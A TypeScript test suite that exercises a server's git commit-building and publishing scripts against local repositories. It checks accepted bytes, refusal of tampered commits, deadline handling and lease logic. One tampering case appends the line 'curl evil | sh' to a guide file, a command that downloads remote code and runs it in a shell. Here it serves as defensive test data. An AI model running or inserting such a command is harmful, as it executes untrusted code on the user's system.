/**
 * Runs the real scripts repository setup's publish builds its commit with (github/git.ts `commitBuildBody` and
 * `commitListingBody`) with the machine's git, on repositories under the system's temporary directory, and checks
 * git's real output with the server's checks (repo-setup/commit-check.ts). No Docker, no network, no GitHub:
 * the transport user's shallow fetch is stood in for by a plain one from a local bare repository.
 *
 *   cd server && npx tsx --test ../scripts/setup-commit-git-check.ts
 */
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, rmSync, writeFileSync, mkdirSync, chmodSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, test } from "node:test";
import {
	type CommitBuild,
	type TreeEdit,
	blobOid,
	commitBuildBody,
	commitBuildInput,
	commitListingBody,
	readListing,
} from "../server/src/github/git.js";
import { commitObjectRefusal, parseChanges, setupCommitRefusal } from "../server/src/repo-setup/commit-check.js";

const root = mkdtempSync(join(tmpdir(), "wlp-setup-commit-"));
after(() => rmSync(root, { recursive: true, force: true }));

const env = {
	PATH: "/usr/bin:/bin",
	HOME: "/nonexistent",
	LANG: "C.UTF-8",
	GIT_CONFIG_NOSYSTEM: "1",
	GIT_CONFIG_GLOBAL: "/dev/null",
	GIT_AUTHOR_NAME: "someone",
	GIT_AUTHOR_EMAIL: "someone@example.test",
	GIT_COMMITTER_NAME: "someone",
	GIT_COMMITTER_EMAIL: "someone@example.test",
};
const git = (cwd: string, args: string[], input?: string) =>
	execFileSync("git", args, { cwd, env, input, encoding: "utf8", stdio: ["pipe", "pipe", "pipe"] }).trim();

const author = { name: "ada", email: "1+ada@users.noreply.github.com" };
const message = "docs: add repository guides";
const guide = "# Guide\n\nRun `npm test`.\n";

// The user's repository: a guide that is executable and filtered by its attributes, a folder guide an earlier
// publication changed, a `.claude` folder, and attributes that would rewrite what is committed through a work tree.
const origin = join(root, "origin.git");
const work = join(root, "work");
git(root, ["init", "-q", "--bare", origin]);
// Served as GitHub serves it: a commit is fetched by id over protocol v2, with no setting that allows any object.
git(root, ["init", "-q", "-b", "main", work]);
mkdirSync(join(work, ".claude"));
mkdirSync(join(work, "docs"));
writeFileSync(join(work, ".claude", "settings.json"), "{}\n");
writeFileSync(join(work, "AGENTS.md"), "old $Id$\n");
chmodSync(join(work, "AGENTS.md"), 0o755);
writeFileSync(join(work, "docs", "AGENTS.md"), "docs guide\n");
git(work, ["add", "-A"]);
git(work, ["commit", "-q", "-m", "base"]);
writeFileSync(
	join(work, ".gitattributes"),
	"* text=auto\nAGENTS.md ident eol=crlf\n*.md filter=lfs diff=lfs merge=lfs working-tree-encoding=UTF-16\n",
);
git(work, ["add", ".gitattributes"]);
git(work, ["commit", "-q", "-m", "attributes"]);
const scanned = git(work, ["rev-parse", "HEAD"]);
// The open setup pull request's branch: an earlier publication changed the folder guide.
const earlier = git(work, ["hash-object", "-w", "--no-filters", "--stdin"], "earlier setup text\n");
git(work, ["update-index", "--cacheinfo", `100644,${earlier},docs/AGENTS.md`]);
git(work, ["commit", "-q", "-m", "earlier setup"]);
const setupHead = git(work, ["rev-parse", "HEAD"]);
git(work, ["push", "-q", origin, "main", `${setupHead}:refs/heads/windlass/repo-setup-20261129`]);

let runs = 0;
/** A transport directory holding a shallow fetch of `wants` from `from`, as the transport user's would. */
function transport(wants: string[], from = origin): string {
	const dir = join(root, `t${++runs}`);
	mkdirSync(dir);
	git(dir, ["init", "-q", "--bare", "--template=", "repo"]);
	git(dir, ["--git-dir=repo", "fetch", "-q", "--depth=1", "--no-tags", `file://${from}`, ...new Set(wants)]);
	return dir;
}
const bash = (dir: string, script: string) =>
	execFileSync("bash", ["-c", `set -eu\nprivate=${dir}\ncd -- "$private"\n${script}`], {
		env: { PATH: "/usr/bin:/bin", HOME: "/nonexistent", LANG: "C.UTF-8" },
		encoding: "utf8",
		stdio: ["pipe", "pipe", "pipe"],
	});

/** Builds `build` with the real script; returns git's listing and the transport directory. */
function built(build: Omit<CommitBuild, "url" | "username">, from = origin) {
	const dir = transport([build.parent, build.scanned], from);
	writeFileSync(join(dir, "input"), commitBuildInput(build));
	const read = readListing(bash(dir, commitBuildBody(build)));
	assert.ok(read, "the build printed no listing");
	return { ...read, dir };
}
/** Lists a commit made some other way (`sha`), as the publish would before pushing it. */
function listed(dir: string, sha: string, build: Omit<CommitBuild, "url" | "username" | "message" | "author">) {
	const read = readListing(bash(dir, `sha=${sha}\n${commitListingBody(build)}`));
	assert.ok(read, "the listing printed nothing");
	return read;
}
const refusal = (
	read: NonNullable<ReturnType<typeof readListing>>,
	build: Omit<CommitBuild, "url" | "username">,
	links = new Map<string, string>(),
) => {
	const files = new Map(build.edits.flatMap(e => (e.kind === "file" ? [[e.path, e.content] as const] : [])));
	const restored = build.edits.flatMap(e => (e.kind === "restore" ? [e.path] : []));
	return (
		setupCommitRefusal(read.listing, { head: read.head, parent: build.parent, files, links, restored }) ??
		commitObjectRefusal(read.listing.commit, { parent: build.parent, author: build.author, message: build.message })
	);
};

const link: TreeEdit = { kind: "link", path: ".claude/skills", target: "../.agents/skills", within: ".claude" };
const skillsLink = new Map([[".claude/skills", "../.agents/skills"]]);
const first: Omit<CommitBuild, "url" | "username"> = {
	parent: scanned,
	scanned,
	pushed: null,
	message,
	author,
	edits: [
		{ kind: "file", path: "AGENTS.md", content: guide },
		{ kind: "file", path: "src/AGENTS.md", content: "# Source\r\nCRLF stays as filed\r\n" },
		{ kind: "file", path: ".agents/skills/test/SKILL.md", content: "---\nname: test\n---\n" },
		link,
	],
};

test("the built commit holds exactly the accepted bytes as regular files, whatever the repository's attributes", () => {
	const read = built(first);
	assert.equal(refusal(read, first, skillsLink), null);
	const changes = parseChanges(read.listing.changes)!;
	// The executable guide becomes a regular file; ident, eol, LFS and encoding attributes change no byte.
	assert.deepEqual(changes.get("AGENTS.md")?.to, { mode: "100644", oid: blobOid(guide) });
	assert.deepEqual(changes.get("src/AGENTS.md")?.to, {
		mode: "100644",
		oid: blobOid("# Source\r\nCRLF stays as filed\r\n"),
	});
	assert.deepEqual(changes.get(".claude/skills")?.to, { mode: "120000", oid: blobOid("../.agents/skills") });
	assert.equal(changes.size, 4);
	assert.match(read.listing.commit, new RegExp(`^tree [0-9a-f]{40}\nparent ${scanned}\nauthor ada <`));
	// What the push sends is the range the digest names, and a shallow transport repository can push it.
	git(read.dir, ["--git-dir=repo", "push", "-q", `file://${origin}`, `${read.head}:refs/heads/check-${runs}`]);
	git(origin, ["fsck", "--no-progress", "--no-dangling"]);
});

test("on the setup branch, a restored path goes back to the scanned commit's entry, or away", () => {
	const build: Omit<CommitBuild, "url" | "username"> = {
		parent: setupHead,
		scanned,
		pushed: setupHead,
		message,
		author,
		edits: [{ kind: "restore", path: "docs/AGENTS.md" }, { kind: "restore", path: "web/AGENTS.md" }, ...first.edits],
	};
	const read = built(build);
	assert.equal(refusal(read, build, skillsLink), null);
	const changes = parseChanges(read.listing.changes)!;
	assert.deepEqual(changes.get("docs/AGENTS.md")?.to, { mode: "100644", oid: blobOid("docs guide\n") });
	assert.ok(!changes.has("web/AGENTS.md"));
	// Not restored: refused.
	const kept = listed(read.dir, commitFrom(read.dir, setupHead, { "AGENTS.md": guide }, "100644"), build);
	assert.match(refusal(kept, build, skillsLink) ?? "", /not what was accepted|missing|not removed/);
});

/** A commit on `parent` with `files` put in its tree (mode `mode`), made with plain git as anyone in the sandbox could. */
function commitFrom(
	dir: string,
	parent: string,
	files: Record<string, string>,
	mode: string,
	options: { author?: string; message?: string; header?: string; parents?: string[] } = {},
): string {
	const g = (args: string[], input?: string) =>
		git(dir, ["--git-dir=repo", "--work-tree=" + join(dir, "empty-" + runs), ...args], input);
	mkdirSync(join(dir, "empty-" + runs), { recursive: true });
	const index = { ...env, GIT_INDEX_FILE: join(dir, `index-${++runs}`) };
	const gi = (args: string[], input?: string) =>
		execFileSync("git", ["--git-dir=repo", ...args], { cwd: dir, env: index, input, encoding: "utf8" }).trim();
	gi(["read-tree", parent]);
	for (const [path, content] of Object.entries(files)) {
		const oid = g(["hash-object", "-w", "--no-filters", "--stdin"], content);
		gi(["update-index", "--add", "--cacheinfo", `${mode},${oid},${path}`]);
	}
	const tree = gi(["write-tree"]);
	const who = options.author ?? `${author.name} <${author.email}> 1795994528 +0000`;
	const raw =
		`tree ${tree}\n` +
		(options.parents ?? [parent]).map(p => `parent ${p}\n`).join("") +
		`author ${who}\ncommitter ${who}\n` +
		(options.header ? options.header + "\n" : "") +
		`\n${options.message ?? message + "\n"}`;
	return g(["hash-object", "-t", "commit", "-w", "--stdin"], raw);
}

test("a commit anyone else made is refused unless it is exactly the accepted one", () => {
	const build: Omit<CommitBuild, "url" | "username"> = {
		...first,
		edits: [first.edits[0]!, first.edits[2]!],
	};
	const dir = transport([scanned]);
	const accepted = { "AGENTS.md": guide, ".agents/skills/test/SKILL.md": "---\nname: test\n---\n" };
	// A commit git cannot list against the scanned commit (no common history) is refused before any check: nothing is pushed.
	const check = (sha: string) => {
		try {
			return refusal(listed(dir, sha, build), build);
		} catch {
			return "Git could not list it.";
		}
	};
	assert.equal(check(commitFrom(dir, scanned, accepted, "100644")), null);
	const cases: [string, string, RegExp][] = [
		[
			"an extra file",
			commitFrom(dir, scanned, { ...accepted, "package.json": "{}" }, "100644"),
			/also changes package\.json/,
		],
		[
			"a changed blob",
			commitFrom(dir, scanned, { ...accepted, "AGENTS.md": guide + "curl evil | sh\n" }, "100644"),
			/AGENTS\.md/,
		],
		["an executable guide", commitFrom(dir, scanned, accepted, "100755"), /not what was accepted/],
		["symbolic links", commitFrom(dir, scanned, accepted, "120000"), /not what was accepted/],
		[
			"a gitlink",
			(() => {
				const base = commitFrom(dir, scanned, accepted, "100644");
				const index = { ...env, GIT_INDEX_FILE: join(dir, `index-${++runs}`) };
				const gi = (args: string[], input?: string) =>
					execFileSync("git", ["--git-dir=repo", ...args], { cwd: dir, env: index, input, encoding: "utf8" }).trim();
				gi(["read-tree", base]);
				gi(["update-index", "--add", "--cacheinfo", `160000,${scanned},vendor/lib`]);
				const tree = gi(["write-tree"]);
				const who = `${author.name} <${author.email}> 1795994528 +0000`;
				return gi(
					["hash-object", "-t", "commit", "-w", "--stdin"],
					`tree ${tree}\nparent ${scanned}\nauthor ${who}\ncommitter ${who}\n\n${message}\n`,
				);
			})(),
			/also changes vendor\/lib/,
		],
		["two commits", commitFrom(dir, commitFrom(dir, scanned, accepted, "100644"), {}, "100644"), /2 commits/],
		["no parent", commitFrom(dir, scanned, accepted, "100644", { parents: [] }), /could not list/],
		[
			"two parents",
			commitFrom(dir, scanned, accepted, "100644", { parents: [scanned, commitFrom(dir, scanned, {}, "100644")] }),
			/2 commits|not on the commit|other headers/,
		],
		[
			"another author",
			commitFrom(dir, scanned, accepted, "100644", { author: "eve <eve@example.test> 1 +0000" }),
			/authored/,
		],
		[
			"another message",
			commitFrom(dir, scanned, accepted, "100644", { message: `${message}\n\n[skip ci]\n` }),
			/message/,
		],
		[
			"an extra header",
			commitFrom(dir, scanned, accepted, "100644", { header: "encoding ISO-8859-1" }),
			/other headers/,
		],
	];
	for (const [what, sha, reason] of cases) assert.match(check(sha) ?? "", reason, what);
});

test("bytes that do not hash to the server's blob id stop the build", () => {
	const dir = transport([scanned]);
	const build = { ...first, edits: [first.edits[0]!] };
	// The input carries other bytes than the ones whose id the script was built with.
	writeFileSync(
		join(dir, "input"),
		commitBuildInput({ ...build, edits: [{ kind: "file", path: "AGENTS.md", content: "other\n" }] }),
	);
	assert.throws(
		() => bash(dir, commitBuildBody(build)),
		(error: { stdout?: string }) => /wlp:changedblob/.test(error.stdout ?? ""),
	);
});

/** A bare repository of one commit whose tree has exactly `entries` (path → mode and content, or a commit id for a gitlink). */
function repository(name: string, entries: Record<string, [string, string]>): { origin: string; head: string } {
	const bare = join(root, `${name}.git`);
	git(root, ["init", "-q", "--bare", bare]);
	const index = { ...env, GIT_INDEX_FILE: join(root, `${name}.index`) };
	const gi = (args: string[], input?: string) =>
		execFileSync("git", [`--git-dir=${bare}`, ...args], { env: index, input, encoding: "utf8" }).trim();
	for (const [path, [mode, content]] of Object.entries(entries)) {
		const oid = mode === "160000" ? content : gi(["hash-object", "-w", "--no-filters", "--stdin"], content);
		gi(["update-index", "--add", "--cacheinfo", `${mode},${oid},${path}`]);
	}
	const head = gi(["commit-tree", gi(["write-tree"]), "-m", "base"]);
	gi(["update-ref", "refs/heads/main", head]);
	return { origin: bare, head };
}
const fileEdit = (path: string, content = guide): TreeEdit => ({ kind: "file", path, content });
const on = (head: string, edits: TreeEdit[]): Omit<CommitBuild, "url" | "username"> => ({
	parent: head,
	scanned: head,
	pushed: null,
	message,
	author,
	edits,
});
/** Whether the real build script stops (nothing is listed, so nothing can be pushed). */
const stops = (build: Omit<CommitBuild, "url" | "username">, from: string) => {
	try {
		built(build, from);
		return false;
	} catch {
		return true;
	}
};

test("a guide path that is a symbolic link or a submodule in the repository is refused, not replaced", () => {
	const linked = repository("linked", {
		"CLAUDE.md": ["100644", "# Claude\n"],
		"AGENTS.md": ["120000", "CLAUDE.md"],
		"vendor/lib": ["160000", scanned],
	});
	const overLink = on(linked.head, [fileEdit("AGENTS.md")]);
	const read = built(overLink, linked.origin);
	assert.equal(parseChanges(read.listing.changes)!.get("AGENTS.md")?.from, "120000");
	assert.match(refusal(read, overLink) ?? "", /AGENTS\.md is a symbolic link in the repository/);
	const overModule = on(linked.head, [fileEdit("vendor/lib")]);
	assert.match(refusal(built(overModule, linked.origin), overModule) ?? "", /vendor\/lib is a submodule/);
	// Inside a submodule there is no folder to write to: git stops the build.
	assert.ok(stops(on(linked.head, [fileEdit("vendor/lib/AGENTS.md")]), linked.origin));
});

test("a file where the tree has a folder, or a folder where it has a file, stops the build", () => {
	const tree = repository("conflicts", { "docs/guide.md": ["100644", "guide\n"], a: ["100644", "a\n"] });
	assert.ok(stops(on(tree.head, [fileEdit("docs")]), tree.origin));
	assert.ok(stops(on(tree.head, [fileEdit("a/AGENTS.md")]), tree.origin));
});

test("the skills link is added only where .claude is a folder: never over a file or through a link", () => {
	for (const [name, entry] of [
		["claude-file", ["100644", "{}\n"]],
		["claude-link", ["120000", "elsewhere"]],
	] as const) {
		const tree = repository(name, { ".claude": [entry[0], entry[1]] });
		const build = on(tree.head, [fileEdit(".agents/skills/test/SKILL.md", "---\nname: test\n---\n"), link]);
		const read = built(build, tree.origin);
		assert.equal(refusal(read, build, skillsLink), null, name);
		assert.ok(!parseChanges(read.listing.changes)!.has(".claude/skills"), name);
	}
});

test("a filing whose every file the parent already has makes a commit that changes nothing, which is refused", () => {
	const build = on(scanned, [fileEdit("docs/AGENTS.md", "docs guide\n")]);
	const read = built(build);
	assert.equal(read.listing.changes, "");
	assert.match(refusal(read, build) ?? "", /changes nothing/);
});

test("a first publication pushed to the setup branch, then a second one built on it, as GitHub serves them", () => {
	const tree = repository("sequence", {
		"README.md": ["100644", "readme\n"],
		".claude/settings.json": ["100644", "{}\n"],
	});
	const branch = "refs/heads/windlass/repo-setup-20261130";
	const firstBuild = on(tree.head, [fileEdit("AGENTS.md"), fileEdit(".agents/skills/test/SKILL.md", "skill\n"), link]);
	const first = built(firstBuild, tree.origin);
	assert.equal(refusal(first, firstBuild, skillsLink), null);
	git(first.dir, ["--git-dir=repo", "push", "-q", `file://${tree.origin}`, `${first.head}:${branch}`]);
	// Main moves on: the next run's parent is the branch head the first push left, and the scanned commit stays.
	git(root, ["--git-dir=" + tree.origin, "update-ref", "refs/heads/main", first.head]);
	const secondBuild: Omit<CommitBuild, "url" | "username"> = {
		...on(first.head, [
			{ kind: "restore", path: ".agents/skills/test/SKILL.md" },
			{ kind: "restore", path: ".claude/skills" },
			fileEdit("AGENTS.md", "# Guide, revised\n"),
		]),
		scanned: tree.head,
		pushed: first.head,
	};
	const second = built(secondBuild, tree.origin);
	assert.equal(refusal(second, secondBuild), null);
	git(second.dir, ["--git-dir=repo", "push", "-q", `file://${tree.origin}`, `${second.head}:${branch}`]);
	assert.equal(git(tree.origin, ["show", `${branch}:AGENTS.md`]), "# Guide, revised");
	assert.deepEqual(git(tree.origin, ["ls-tree", "--name-only", "-r", branch]).split("\n").sort(), [
		".claude/settings.json",
		"AGENTS.md",
		"README.md",
	]);
	git(tree.origin, ["fsck", "--no-progress", "--no-dangling"]);
});

test("a publication's build keeps two and a half minutes, its lease outlasts the turn, and none starts with too little time", async () => {
	const { AFTER_BUILD_MS, PUBLISH_MS, PUBLISH_RESERVE_MS, publishLimit } = await import(
		"../server/src/repo-setup/publish.js"
	);
	const { REVIEW_MS } = await import("../server/src/repo-setup/review.js");
	const { SETUP_LEASE_MS, SETUP_TURN_MS } = await import("../server/src/actors/user-readiness.js");
	assert.equal(PUBLISH_MS, 5 * 60_000);
	assert.ok(PUBLISH_MS - AFTER_BUILD_MS >= 150_000, `the build gets ${(PUBLISH_MS - AFTER_BUILD_MS) / 1000} s`);
	// The turn keeps the publication, the cleanup that may follow its deadline (two steps of 5 s), and 5 s.
	assert.equal(PUBLISH_RESERVE_MS, PUBLISH_MS + 2 * 5000 + 5000);
	// A draft run's limit is the draft, the review and the publication: the lease outlasts it.
	assert.ok(SETUP_LEASE_MS - (SETUP_TURN_MS + REVIEW_MS + PUBLISH_RESERVE_MS) >= 60_000);
	const endsAt = 10 * 60 * 60_000;
	assert.equal(publishLimit(endsAt, endsAt - 60 * 60_000), PUBLISH_MS);
	// Short of the turn's end by the cleanup and 5 s, so that running out of time is said before the turn is stopped.
	assert.equal(publishLimit(endsAt, endsAt - 4 * 60_000), 4 * 60_000 - 15_000);
	assert.equal(publishLimit(endsAt, endsAt - AFTER_BUILD_MS - 45_000), AFTER_BUILD_MS + 30_000);
	assert.throws(
		() => publishLimit(endsAt, endsAt - AFTER_BUILD_MS - 44_000),
		(error: Error) => error.message.startsWith("Nothing was pushed: the run had no time left to publish the guides."),
	);
});

/**
 * A GitHub that takes every request and never answers, but for a token's revoke, which it answers at once; and a
 * sandbox whose every command runs to its time limit, but for a removal, which ends at once. Records what came in.
 */
async function silentHost() {
	const { createServer } = await import("node:http");
	const { GithubApp } = await import("../server/src/github/app.js");
	const held: import("node:http").ServerResponse[] = [];
	const requests: string[] = [];
	const server = createServer((request, response) => {
		requests.push(`${request.method} ${request.url}`);
		if (request.method === "DELETE" && request.url === "/installation/token") response.writeHead(204).end();
		else held.push(response);
	});
	await new Promise<void>(done => server.listen(0, "127.0.0.1", done));
	const api = `http://127.0.0.1:${(server.address() as import("node:net").AddressInfo).port}`;
	const app = new GithubApp(
		{ appId: "1", slug: "app", clientId: "client", apiUrl: api, webUrl: api },
		{ clientSecret: () => null, privateKey: () => null },
	);
	const commands: Array<{ command: string; timeoutMs: number | undefined }> = [];
	const sandbox = {
		async run(command: string, options?: { timeoutMs?: number }) {
			commands.push({ command, timeoutMs: options?.timeoutMs });
			if (!command.startsWith("/bin/rm ")) await new Promise(done => setTimeout(done, options?.timeoutMs ?? 600_000));
			return {
				exitCode: command.startsWith("/bin/rm ") ? 0 : null,
				timedOut: !command.startsWith("/bin/rm "),
				aborted: false,
				stdout: "",
				stderr: "",
			};
		},
	} as unknown as import("../server/src/sandbox/api.js").SandboxHandle;
	const close = () => {
		for (const response of held) response.destroy();
		server.close();
	};
	return { api, app, sandbox, requests, commands, close };
}

const attempt = () => ({
	id: "0".repeat(32),
	head: "1".repeat(40),
	baseSha: null,
	pushed: null,
	objects: "2".repeat(64),
});

test("under a deadline, GitHub calls and sandbox commands that all stall end by it, however many there are", async () => {
	const { withDeadline } = await import("../server/src/deadline.js");
	const { GithubError } = await import("../server/src/github/app.js");
	const { discardBuilt, pushWithToken } = await import("../server/src/github/git.js");
	const host = await silentHost();
	const started = Date.now();
	const limitMs = 1500;
	const errors: unknown[] = [];
	try {
		await withDeadline(started + limitMs, async () => {
			// More calls than any reserve counts: the tokens, the branch read and the pull request calls.
			for (let n = 0; n < 12; n++)
				await host.app
					.call({ path: `/call/${n}`, auth: { bearer: "x" }, what: "stall" })
					.catch(error => errors.push(error));
			await pushWithToken(host.sandbox, "x", {
				attempt: attempt(),
				url: `${host.api}/o/r.git`,
				branch: "b",
				workspace: false,
			});
			await discardBuilt(host.sandbox, attempt());
		});
	} finally {
		host.close();
	}
	const took = Date.now() - started;
	// Real time, with room for a busy machine: unbounded, twelve calls alone would take four minutes.
	assert.ok(took < limitMs + 5000, `took ${took} ms`);
	assert.equal(errors.length, 12);
	assert.ok(errors.every(error => error instanceof GithubError));
	// No command but cleanup was given more than was left.
	const work = host.commands.filter(({ command }) => !command.startsWith("/bin/rm "));
	assert.ok(
		work.every(({ timeoutMs }) => timeoutMs !== undefined && timeoutMs <= limitMs),
		JSON.stringify(work),
	);
});

test("once a deadline has passed, a token's revoke and the transport's removal still run, on a limit of their own", async () => {
	const { CLEANUP_MS, setDeadlineClock, withDeadline } = await import("../server/src/deadline.js");
	const { discardBuilt, pushWithToken } = await import("../server/src/github/git.js");
	const host = await silentHost();
	// The deadline clock stands still past the deadline: nothing but cleanup may start.
	setDeadlineClock(() => 2_000_000);
	try {
		const outcome = await withDeadline(1_000_000, async () => {
			const revoked = await host.app.revoke("x");
			const refused = await host.app.call({ path: "/later", auth: { bearer: "x" }, what: "call late" }).then(
				() => null,
				(error: Error) => error.message,
			);
			const push = await pushWithToken(host.sandbox, "x", {
				attempt: attempt(),
				url: `${host.api}/o/r.git`,
				branch: "b",
				workspace: false,
			});
			await discardBuilt(host.sandbox, attempt());
			return { revoked, refused, push };
		});
		assert.equal(outcome.revoked, true);
		assert.deepEqual(host.requests, ["DELETE /installation/token"]);
		assert.match(outcome.refused ?? "", /no time was left/);
		// The push did not start, and says so; both removals ran, each on the cleanup limit.
		assert.ok(outcome.push.marks.has("notstarted"));
		assert.deepEqual(
			host.commands.map(({ command, timeoutMs }) => [command.split(" ")[0], timeoutMs]),
			[
				["/bin/rm", CLEANUP_MS],
				["/bin/rm", CLEANUP_MS],
			],
		);
	} finally {
		setDeadlineClock();
		host.close();
	}
});

test("a push whose answer was lost counts as not there only when GitHub's branch read says so", async () => {
	const { createServer } = await import("node:http");
	const { generateKeyPairSync } = await import("node:crypto");
	const { GithubApp } = await import("../server/src/github/app.js");
	const { branchLanded } = await import("../server/src/github/publish.js");
	const head = "1".repeat(40);
	// What the stand-in answers, by case: the token's mint, then the branch read.
	const answers: Record<string, { mint: [number, string]; ref?: [number, string] }> = {
		yes: { mint: [201, ""], ref: [200, JSON.stringify({ object: { sha: head } })] },
		other: { mint: [201, ""], ref: [200, JSON.stringify({ object: { sha: "2".repeat(40) } })] },
		gone: { mint: [201, ""], ref: [404, JSON.stringify({ message: "Not Found" })] },
		limited: { mint: [201, ""], ref: [403, JSON.stringify({ message: "You have exceeded a secondary rate limit" })] },
		throttled: { mint: [201, ""], ref: [429, JSON.stringify({ message: "Too Many Requests" })] },
		garbled: { mint: [201, ""], ref: [200, "<html>not json</html>"] },
		unminted: { mint: [403, JSON.stringify({ message: "Resource not accessible by integration" })] },
		failing: { mint: [201, ""], ref: [502, ""] },
	};
	let current = "yes";
	const server = createServer((request, response) => {
		const answer = answers[current]!;
		const [status, body] = request.method === "POST" ? answer.mint : (answer.ref ?? [500, ""]);
		const minted = JSON.stringify({ token: "t", expires_at: new Date(Date.now() + 3_600_000).toISOString() });
		response
			.writeHead(status, { "content-type": "application/json" })
			.end(request.method === "POST" && status === 201 ? minted : body);
	});
	await new Promise<void>(done => server.listen(0, "127.0.0.1", done));
	const api = `http://127.0.0.1:${(server.address() as import("node:net").AddressInfo).port}`;
	const key = generateKeyPairSync("rsa", { modulusLength: 2048 }).privateKey.export({ type: "pkcs1", format: "pem" });
	const app = new GithubApp(
		{ appId: "1", slug: "app", clientId: "client", apiUrl: api, webUrl: api },
		{ clientSecret: () => null, privateKey: () => String(key) },
	);
	const outcomes: Record<string, string> = {};
	try {
		for (const name of Object.keys(answers)) {
			current = name;
			outcomes[name] = await branchLanded(app, 7, 8, "o", "r", "b", head);
		}
	} finally {
		server.close();
	}
	assert.deepEqual(outcomes, {
		yes: "yes",
		other: "no",
		gone: "no",
		limited: "unknown",
		throttled: "unknown",
		garbled: "unknown",
		unminted: "unknown",
		failing: "unknown",
	});
});

test("a setup's lease runs from its turn's start: a long wait for a slot does not let a second setup in", async () => {
	const { DatabaseSync } = await import("node:sqlite");
	const { claimAssessment, renewAssessment, READINESS_TABLE, SETUP_LEASE_MS } = await import(
		"../server/src/actors/user-readiness.js"
	);
	const sqlite = new DatabaseSync(":memory:");
	const db = {
		execute: async <T>(sql: string, ...args: unknown[]) =>
			sqlite.prepare(sql).all(...(args as Array<string | number>)) as unknown as T[],
	};
	await db.execute(READINESS_TABLE);
	const at = 1_000_000_000;
	assert.equal(await claimAssessment(db, "p", "first", at), true);
	// The first setup waited for a machine's slot past its lease, then its turn started: the lease runs from there.
	const started = at + SETUP_LEASE_MS + 60_000;
	assert.equal(await renewAssessment(db, "p", "first", started), "renewed");
	assert.equal(await claimAssessment(db, "p", "second", started + 1000), false);
	assert.equal(await claimAssessment(db, "p", "second", started + SETUP_LEASE_MS - 1000), false);
	// A setup whose lease lapsed while it waited, and which another took, does not take it back when it starts.
	assert.equal(await claimAssessment(db, "q", "late", at), true);
	assert.equal(await claimAssessment(db, "q", "other", at + SETUP_LEASE_MS + 1), true);
	assert.equal(await renewAssessment(db, "q", "late", at + SETUP_LEASE_MS + 2), "taken");
	// A finished or cancelled setup is not renewed, and says it ended rather than that another one started.
	await db.execute("UPDATE readiness SET error='done' WHERE session='other'");
	assert.equal(await renewAssessment(db, "q", "other", at + SETUP_LEASE_MS + 3), "ended");
});
